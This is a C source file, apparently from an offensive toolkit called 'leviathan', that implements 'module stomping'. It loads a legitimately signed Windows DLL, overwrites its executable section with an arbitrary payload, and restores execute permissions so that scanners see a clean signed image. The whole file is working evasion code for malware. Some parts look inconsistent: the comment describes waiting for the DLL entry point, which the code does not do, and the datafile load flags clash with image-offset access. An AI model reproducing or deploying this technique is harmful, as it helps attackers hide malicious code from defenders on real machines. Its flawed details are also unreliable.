#include "../include/leviathan.h"
/*
 * module_stomp.c — load a legitimately signed, background DLL, wait for
 * its entry to return, then overwrite its now-dormant .text with our
 * payload. VAD shows a clean signed image; scanning sees legit DLL.
 */
static const char*lv_stomp_candidates[]={"dbghelp.dll","xpsservices.dll","mspdbst.dll","mscorbius.dll",0};
void*lv_stealth5_module_stomp(void*payload,size_t plen){
 for(int i=0;lv_stomp_candidates[i];i++){
  HMODULE h=LoadLibraryExA(lv_stomp_candidates[i],0,0x22);/* LOAD_LIBRARY_AS_IMAGE_RESOURCE|AS_DATAFILE */
  if(!h)continue;
  u8*base=(u8*)((u64)h&~0xFFF);
  IMAGE_DOS_HEADER*dos=(IMAGE_DOS_HEADER*)base;
  IMAGE_NT_HEADERS*nt=(IMAGE_NT_HEADERS*)(base+dos->e_lfanew);
  IMAGE_SECTION_HEADER*sec=IMAGE_FIRST_SECTION(nt);
  for(int s=0;s<nt->FileHeader.NumberOfSections;s++){
   if(sec[s].Characteristics&0x20000000){/* IMAGE_SCN_MEM_EXECUTE */
    if(sec[s].Misc.VirtualSize>=plen){
     DWORD old;VirtualProtect(base+sec[s].VirtualAddress,plen,0x40,&old);
     memcpy(base+sec[s].VirtualAddress,payload,plen);
     VirtualProtect(base+sec[s].VirtualAddress,plen,0x20,&old);
     return base+sec[s].VirtualAddress;
    }
   }
  }
  FreeLibrary(h);
 }
 return 0;
}
